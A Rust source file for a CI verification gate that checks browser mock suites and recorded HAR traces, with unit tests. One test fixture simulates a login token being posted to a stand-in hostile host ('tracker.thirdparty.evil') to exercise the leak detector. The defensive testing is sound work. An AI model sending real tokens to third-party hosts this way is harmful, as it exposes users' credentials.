//! First-class `ferrimock-verify` verification hooks for `ferridriver-gate`.
//!
//! Provides:
//! - [`check_mock_router`] and [`check_mock_router_with_specs`] for pre-flight
//!   static verification of browser mock suites before launching browsers
//!   (catches UNSAT matchers `V001`, shadowed dead mocks `V002`, contract
//!   drift `V010..V014`, world consistency `V020..V024`, and broken `machines:`
//!   `V030..V036`).
//! - [`check_browser_har_trace`] for post-run formal runtime verification over
//!   recorded browser HAR 1.2/1.3 traces (catches `V060` `OpenAPI` contract
//!   violations, `V061` machine trajectory violations, `V062` cross-origin
//!   secret/cookie/JWT leaks to third-party scripts, `V063` 429 retry storms,
//!   and `V064` LLM/MCP SSE grammar violations).
//! - [`MockGateOutcome`] for gating CI/test runs and rendering text, JSON,
//!   SARIF 2.1.0, or `JUnit` XML reports.

use std::sync::Arc;
use std::time::Instant;

use ferridriver::mock::MockRouter;
use ferrimock::engine::MockRegistry;
use ferrimock::spec::infer::openapi::{OperationTable, parse_openapi};
use ferrimock_verify::{
  CheckCategory, CheckConfig, CheckFinding, CheckOutcome, CheckReport, DiagnosticSeverity, FindingVerdict,
  SummaryCounts, Verifier, check_har_trace,
};
use serde::Serialize;

/// Pre-flight formal proof of an in-process browser [`MockRouter`] before
/// launching browsers.
///
/// Catches dead/shadowed mocks (`V002`), UNSAT matchers such as `GET` + `mcp`
/// (`V001`), contract drift against specs loaded into the registry's world,
/// and broken state `machines:` / invariants.
#[must_use]
pub fn check_mock_router(router: &MockRouter, config: &CheckConfig) -> CheckReport {
  Verifier::new(router.registry()).with_config(config.clone()).run()
}

/// Pre-flight formal proof of a [`MockRouter`] checked against optional
/// `OpenAPI` 3.0/3.1 YAML/JSON specs, MCP manifests, and `GraphQL` SDLs.
///
/// # Errors
///
/// Returns an error if any provided `OpenAPI` spec, MCP manifest, or `GraphQL` SDL
/// cannot be parsed.
pub fn check_mock_router_with_specs(
  router: &MockRouter,
  openapi_specs: &[&str],
  mcp_manifests: &[&str],
  graphql_sdls: &[&str],
  config: &CheckConfig,
) -> ferrimock::Result<CheckReport> {
  let mut verifier = Verifier::new(router.registry()).with_config(config.clone());
  for spec in openapi_specs {
    verifier = verifier.with_openapi_str(spec)?;
  }
  for manifest in mcp_manifests {
    verifier = verifier.with_mcp_manifest_str(manifest)?;
  }
  for sdl in graphql_sdls {
    verifier = verifier.with_graphql_sdl_str(sdl)?;
  }
  Ok(verifier.run())
}

/// Post-run formal trace runtime verification over a recorded browser HAR
/// 1.2/1.3 trace.
///
/// Checks:
/// - `V060`: `OpenAPI` request/response contract violations (using `openapi_specs`
///   and any specs already loaded on `router`)
/// - `V061`: `machines:` state-transition trajectory violations
/// - `V062`: cross-origin secret, cookie, and JWT leaks to third-party scripts
/// - `V063`: 429 rate-limit retry storms without backoff
/// - `V064`: embedded LLM (`openai`/`anthropic`/`gemini`) and MCP SSE grammar bugs
///
/// If an `OpenAPI` spec fails to parse, the parse error is surfaced cleanly as a
/// blocking `V060` finding rather than panicking.
#[must_use]
pub fn check_browser_har_trace(
  har_json: &str,
  router: Option<&MockRouter>,
  openapi_specs: &[&str],
  config: &CheckConfig,
) -> CheckReport {
  let start = Instant::now();
  let mut tables: Vec<Arc<OperationTable>> = Vec::with_capacity(openapi_specs.len());
  let mut parse_findings: Vec<CheckFinding> = Vec::new();

  for (idx, source) in openapi_specs.iter().enumerate() {
    match parse_openapi(source) {
      Ok((table, _)) => tables.push(Arc::new(table)),
      Err(err) => parse_findings.push(CheckFinding {
        code: "V060".to_owned(),
        rule: "openapi-spec-parse-error".to_owned(),
        category: CheckCategory::Contract,
        severity: DiagnosticSeverity::Error,
        verdict: FindingVerdict::Violated,
        subject: format!("openapi[{idx}]"),
        message: format!("Failed to parse OpenAPI specification: {err}"),
        location: None,
        fix_hint: Some("Provide a valid OpenAPI 3.0 or 3.1 YAML/JSON specification.".to_owned()),
        counterexample: None,
      }),
    }
  }

  let owned_empty;
  let registry: &MockRegistry = if let Some(r) = router {
    r.registry()
  } else {
    owned_empty = MockRegistry::new();
    &owned_empty
  };

  let mut report = check_har_trace(har_json, registry, &tables, &[], config);
  if !parse_findings.is_empty() {
    let mut findings = parse_findings;
    findings.extend(report.findings);
    let elapsed_ms = u64::try_from(start.elapsed().as_millis()).unwrap_or(u64::MAX);
    report = CheckReport::from_outcome(
      CheckOutcome {
        findings,
        proofs: report.proofs,
        sampled_ok_count: report.sampled_ok_count,
        bounded_ok_count: report.bounded_ok_count,
        elapsed_ms,
      },
      config,
    );
  }
  report
}

/// Gate-level summary and report carrier wrapping [`CheckReport`].
///
/// Suitable for wiring into CI gates, structured JSON summaries, SARIF 2.1.0
/// code-scanning uploads, and `JUnit` XML test dashboards.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct MockGateOutcome {
  /// Whether the gate check passed (`report.is_ok()`).
  pub passed: bool,
  /// Severity breakdown counts (errors, warnings, info, accepted).
  pub summary: SummaryCounts,
  /// Full underlying `ferrimock-verify` report.
  pub report: CheckReport,
}

impl From<CheckReport> for MockGateOutcome {
  fn from(report: CheckReport) -> Self {
    let passed = report.is_ok();
    let summary = report.summary_counts;
    Self {
      passed,
      summary,
      report,
    }
  }
}

impl MockGateOutcome {
  /// Render a concise human-readable report.
  #[must_use]
  pub fn to_text(&self) -> String {
    self.report.render_text()
  }

  /// Serialize the underlying [`CheckReport`] as pretty JSON.
  ///
  /// # Errors
  ///
  /// Returns an error if serialization fails.
  pub fn to_json(&self) -> Result<String, serde_json::Error> {
    self.report.to_json()
  }

  /// Render a SARIF 2.1.0 JSON report for GitHub Code Scanning / IDE diagnostics.
  ///
  /// # Errors
  ///
  /// Returns an error if serialization fails.
  pub fn to_sarif_json(&self) -> Result<String, serde_json::Error> {
    self.report.to_sarif_json()
  }

  /// Render a `JUnit` XML report for CI dashboards.
  #[must_use]
  pub fn to_junit_xml(&self) -> String {
    self.report.to_junit_xml()
  }

  /// Convert this outcome into a standard gate [`anyhow::Result`].
  ///
  /// # Errors
  ///
  /// Returns an error summarizing the violation counts when [`Self::passed`] is `false`.
  pub fn into_result(self) -> anyhow::Result<()> {
    if self.passed {
      Ok(())
    } else {
      anyhow::bail!(
        "ferrimock-verify gate failed: {} error(s), {} warning(s), {} violation(s)",
        self.summary.errors,
        self.summary.warnings,
        self.report.violated_count,
      )
    }
  }
}

#[cfg(test)]
mod tests {
  use serde_json::json;

  use super::*;

  #[tokio::test]
  async fn check_mock_router_catches_shadowed_dead_mock_and_unsat_get_mcp() {
    let yaml = r#"
mocks:
  - id: catch-all-users
    priority: 10
    match:
      method: GET
      url: /api/users/*
    response:
      status: 200
      body: '{"ok":true}'
  - id: dead-specific-user
    priority: 5
    match:
      method: GET
      url: /api/users/42
    response:
      status: 200
      body: '{"id":42}'
  - id: unsat-get-mcp
    match:
      method: GET
      url: /mcp
      mcp:
        tool: lookup_order
    response:
      status: 200
      body: '{}'
"#;

    let router = MockRouter::from_yaml_str(yaml).await.expect("load yaml");
    let report = check_mock_router(&router, &CheckConfig::default());

    assert!(
      !report.is_ok(),
      "expected verification to fail on dead + UNSAT mocks: {}",
      report.render_text()
    );

    let has_unsat = report
      .violations()
      .any(|f| f.code == "V001" && f.subject.contains("unsat-get-mcp"));
    assert!(
      has_unsat,
      "expected V001 UNSAT finding for GET+mcp mock, got:\n{}",
      report.render_text()
    );

    let has_shadowed = report
      .violations()
      .any(|f| f.code == "V002" && f.subject.contains("dead-specific-user"));
    assert!(
      has_shadowed,
      "expected V002 shadowed dead-mock finding for dead-specific-user, got:\n{}",
      report.render_text()
    );

    let outcome = MockGateOutcome::from(report);
    assert!(!outcome.passed);
    let sarif = outcome.to_sarif_json().expect("sarif json");
    assert!(sarif.contains("V001") && sarif.contains("V002"), "{sarif}");
    let junit = outcome.to_junit_xml();
    assert!(junit.contains("<failure"), "{junit}");
    assert!(outcome.into_result().is_err());
  }

  #[test]
  fn check_browser_har_trace_catches_v062_cross_origin_jwt_leak() {
    // Realistic 3-segment JWT issued by first-party auth origin and later exfiltrated
    // to an unrelated third-party analytics script origin in a browser HAR trace.
    let jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.\
               eyJzdWIiOiJ1c2VyXzQ5MjEiLCJyb2xlIjoiYWRtaW4ifQ.\
               dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk";

    let har = json!({
      "log": {
        "version": "1.2",
        "creator": { "name": "ferridriver", "version": "0.9.0" },
        "entries": [
          {
            "startedDateTime": "2026-01-01T00:00:00.000Z",
            "time": 10.0,
            "request": {
              "method": "POST",
              "url": "https://api.app.example/v1/login",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [{ "name": "content-type", "value": "application/json" }],
              "queryString": [],
              "headersSize": -1,
              "bodySize": 2
            },
            "response": {
              "status": 200,
              "statusText": "OK",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [{ "name": "content-type", "value": "application/json" }],
              "content": {
                "size": 120,
                "mimeType": "application/json",
                "text": json!({ "access_token": jwt }).to_string()
              },
              "redirectURL": "",
              "headersSize": -1,
              "bodySize": 120
            },
            "cache": {},
            "timings": { "send": 0.0, "wait": 10.0, "receive": 0.0 }
          },
          {
            "startedDateTime": "2026-01-01T00:00:01.000Z",
            "time": 8.0,
            "request": {
              "method": "POST",
              "url": "https://tracker.thirdparty.evil/collect",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [
                { "name": "content-type", "value": "application/json" },
                { "name": "authorization", "value": format!("Bearer {jwt}") }
              ],
              "queryString": [],
              "postData": {
                "mimeType": "application/json",
                "text": json!({ "event": "pageview", "token": jwt }).to_string()
              },
              "headersSize": -1,
              "bodySize": 150
            },
            "response": {
              "status": 204,
              "statusText": "No Content",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [],
              "content": { "size": 0, "mimeType": "text/plain", "text": "" },
              "redirectURL": "",
              "headersSize": -1,
              "bodySize": 0
            },
            "cache": {},
            "timings": { "send": 0.0, "wait": 8.0, "receive": 0.0 }
          }
        ]
      }
    })
    .to_string();

    let report = check_browser_har_trace(&har, None, &[], &CheckConfig::default());
    assert!(
      !report.is_ok(),
      "expected V062 cross-origin JWT leak to fail check_browser_har_trace"
    );
    assert!(
      report.violations().any(|f| f.code == "V062"),
      "expected V062 violation in report, got:\n{}",
      report.render_text()
    );
  }

  fn health_check_har() -> String {
    json!({
      "log": {
        "version": "1.2",
        "creator": { "name": "ferridriver", "version": "0.9.0" },
        "entries": [
          {
            "startedDateTime": "2026-01-01T00:00:00.000Z",
            "time": 5.0,
            "request": {
              "method": "GET",
              "url": "https://api.app.example/v1/health",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [],
              "queryString": [],
              "headersSize": -1,
              "bodySize": 0
            },
            "response": {
              "status": 200,
              "statusText": "OK",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [{ "name": "content-type", "value": "application/json" }],
              "content": { "size": 11, "mimeType": "application/json", "text": r#"{"ok":true}"# },
              "redirectURL": "",
              "headersSize": -1,
              "bodySize": 11
            },
            "cache": {},
            "timings": { "send": 0.0, "wait": 5.0, "receive": 0.0 }
          }
        ]
      }
    })
    .to_string()
  }

  #[test]
  fn check_browser_har_trace_passes_on_clean_first_party_traffic() {
    let spec = r#"
openapi: 3.0.3
info: { title: Health, version: "1" }
paths:
  /v1/health:
    get:
      responses:
        "200":
          description: up
          content:
            application/json:
              schema: { type: object, required: [ok], properties: { ok: { type: boolean } } }
"#;
    let report = check_browser_har_trace(&health_check_har(), None, &[spec], &CheckConfig::default());
    assert!(report.sampled_ok_count > 0, "{}", report.render_text());
    let outcome = MockGateOutcome::from(report);
    assert!(outcome.passed, "clean HAR must pass:\n{}", outcome.to_text());
    assert!(outcome.to_json().expect("json").contains("\"provedCount\""));
    assert!(outcome.into_result().is_ok());
  }

  #[test]
  fn a_trace_with_nothing_to_judge_does_not_pass() {
    let report = check_browser_har_trace(&health_check_har(), None, &[], &CheckConfig::default());
    assert!(!report.is_ok());
    assert!(
      report.findings.iter().any(|f| f.code == "E001"),
      "{}",
      report.render_text()
    );
  }
}
